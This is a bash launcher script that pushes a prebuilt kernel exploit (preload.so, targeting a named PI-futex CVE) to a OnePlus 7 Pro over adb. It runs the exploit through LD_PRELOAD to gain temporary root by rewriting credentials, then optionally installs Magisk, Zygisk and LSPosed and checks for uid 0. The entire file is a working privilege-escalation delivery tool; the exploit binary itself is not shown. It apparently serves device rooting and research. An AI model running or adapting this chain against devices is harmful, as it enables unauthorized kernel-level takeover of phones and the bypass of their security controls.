#!/usr/bin/env bash
# Temporary root on OnePlus 7 Pro (GM1910, 4.14.190-perf+ / SM8150)
# via CVE-2026-43499 (PI-futex proxy-lock rollback) + sigreturn vregs
# overlay + parked select() fops table, then a cred rewrite.
#
#   ./run-root.sh                 # root + Magisk + Zygisk (auto-detect)
#   ./run-root.sh -s <serial>     # choose a device
#   ./run-root.sh -m              # Magisk only (no Zygisk)
#   ./run-root.sh -z              # force Zygisk (skip the provider check)
#   ./run-root.sh -lsp            # force LSPosed recovery (implies -z)
#   ./run-root.sh -n              # exploit only (no Magisk)
#   ./run-root.sh -k              # keep the pushed payload on the device
#   ./run-root.sh -h              # help
#
# Root and Magisk modes end with SELinux Enforcing; a reboot clears the session.
set -euo pipefail

norm() { printf '%s' "$1" | tr '\\' '/'; }
self=$(norm "$0")
case "$self" in
    /*) ;;
    *) self="$(norm "$PWD")/$self" ;;
esac
ROOT=$(dirname "$self")
[ -f "$ROOT/run-root.sh" ] || { echo "cannot locate run-root.sh" >&2; exit 1; }
cd "$ROOT"

SERIAL=""
KEEP=0
MAGISK=1
ZYG=1
FORCE_Z=0
FORCE_LSP=0
while [ $# -gt 0 ]; do
    case "$1" in
        -s|--serial) SERIAL=${2:-}; [ -n "$SERIAL" ] || { echo "-s needs a value" >&2; exit 2; }; shift 2 ;;
        -m|--magisk) MAGISK=1; ZYG=0; shift ;;
        -z|--zygisk) MAGISK=1; ZYG=1; FORCE_Z=1; shift ;;
        -lsp|--lsposed) MAGISK=1; ZYG=1; FORCE_Z=1; FORCE_LSP=1; shift ;;
        -n|--self) MAGISK=0; ZYG=0; shift ;;
        -k|--keep) KEEP=1; shift ;;
        -h|--help)
            sed -n '2,15p' "$0" | sed 's/^# \{0,1\}//'
            exit 0 ;;
        *) echo "unknown option: $1 (try -h)" >&2; exit 2 ;;
    esac
done

DEV_TMP=${DEV_TMP:-/data/local/tmp}
BIN=${BIN:-research/cve-2026-43499/attempt/exploit/preload.so}
PAYLOAD=lspriv-root.so

step() { printf '==> %s\n' "$*"; }
ok()   { printf '  ok %s\n' "$*"; }
die()  { printf 'FAILED: %s\n' "$*" >&2; exit 1; }

[ -f "$BIN" ] || die "payload missing: $BIN (run make -C research/cve-2026-43499/attempt/exploit)"

ADB=(adb)
if [ -z "$SERIAL" ]; then
    count=$("${ADB[@]}" devices | awk 'NR>1 && $2=="device"{n++} END{print n+0}')
    [ "$count" = "1" ] || die "expected exactly one device (use -s <serial>)"
else
    ADB+=(-s "$SERIAL")
fi

step "device"
"${ADB[@]}" shell 'test "$(getprop sys.boot_completed)" = 1' || die "device not booted"
"${ADB[@]}" shell 'id' | sed 's/^/  /'
ok "boot completed"

step "push payload"
"${ADB[@]}" push "$BIN" "$DEV_TMP/$PAYLOAD" >/dev/null
ok "$DEV_TMP/$PAYLOAD"

if [ "$MAGISK" = 1 ]; then
    MAGISK_BIN=${MAGISK_BIN:-artifacts/magisk/magisk}
    MAGISK_STAGE=${MAGISK_STAGE:-artifacts/magisk/stage}
    [ -f "$MAGISK_BIN" ] || die "magisk binary missing: $MAGISK_BIN (run tooling/fetch-magisk.sh)"
    [ -d "$MAGISK_STAGE/lib/arm64-v8a" ] || die "magisk stage missing: $MAGISK_STAGE (run tooling/fetch-magisk.sh)"
    "${ADB[@]}" push "$MAGISK_BIN" "$DEV_TMP/magisk" >/dev/null
    "${ADB[@]}" push "$MAGISK_STAGE/lib/arm64-v8a" "$DEV_TMP/magisk-libs" >/dev/null
    "${ADB[@]}" push "$MAGISK_STAGE/assets" "$DEV_TMP/magisk-assets" >/dev/null
    "${ADB[@]}" push scripts/device/magisk-setup.sh "$DEV_TMP/magisk-setup.sh" >/dev/null
    "${ADB[@]}" push scripts/device/magisk-seed.sh "$DEV_TMP/magisk-seed.sh" >/dev/null
    step "activate magisk (tmpfs + policy + Enforcing; about a minute)"
    "${ADB[@]}" shell "cd $DEV_TMP; chmod 755 magisk magisk-setup.sh magisk-seed.sh; LSPRIV_PERMISSIVE=1 LD_PRELOAD=./$PAYLOAD sh ./magisk-setup.sh" || true
    if [ "$ZYG" = 1 ]; then
        "${ADB[@]}" push scripts/device/magisk-zygisk.sh "$DEV_TMP/magisk-zygisk.sh" >/dev/null
        step "activate zygisk (generic: sepolicy + boot stages + zygote restart)"
        "${ADB[@]}" shell "/debug_ramdisk/magisk su -c 'FORCE_Z=$FORCE_Z FORCE_LSP=$FORCE_LSP sh $DEV_TMP/magisk-zygisk.sh'" || true
        sleep 2
    fi
    step "verify"
    "${ADB[@]}" shell 'getenforce; /debug_ramdisk/magisk -v; /debug_ramdisk/magisk su -c "id -u"' | sed 's/^/  /'
    "${ADB[@]}" shell 'ps -A -o PID,USER,NAME 2>/dev/null | grep magiskd' | sed 's/^/  /'
    "${ADB[@]}" shell 'getenforce' | tr -d '\r' | grep -qx Enforcing || die "SELinux is not Enforcing"
    ok "magisk is installed for this session; su: /debug_ramdisk/magisk su -c '<cmd>'"
    ok "Enforcing kept; reboot clears the session"
    exit 0
fi

step "run exploit (about a minute; temporary root)"
out=$("${ADB[@]}" shell "cd $DEV_TMP && LD_PRELOAD=./$PAYLOAD id" 2>&1 || true)
printf '%s\n' "$out" | sed 's/^/  /'

printf '%s\n' "$out" | grep -q 'root child status=0' \
    || die "root chain did not complete (see the log above)"

step "verify"
"${ADB[@]}" shell 'getenforce' | sed 's/^/  selinux: /'
printf '%s\n' "$out" | grep -q 'uid=0 euid=0' || die "cred rewrite not confirmed"

if [ "$KEEP" = 0 ]; then
    step "cleanup"
    "${ADB[@]}" shell "rm -f $DEV_TMP/$PAYLOAD $DEV_TMP/log_*.txt" || true
    ok "payload removed"
fi

ok "temporary root; reboot to clear"
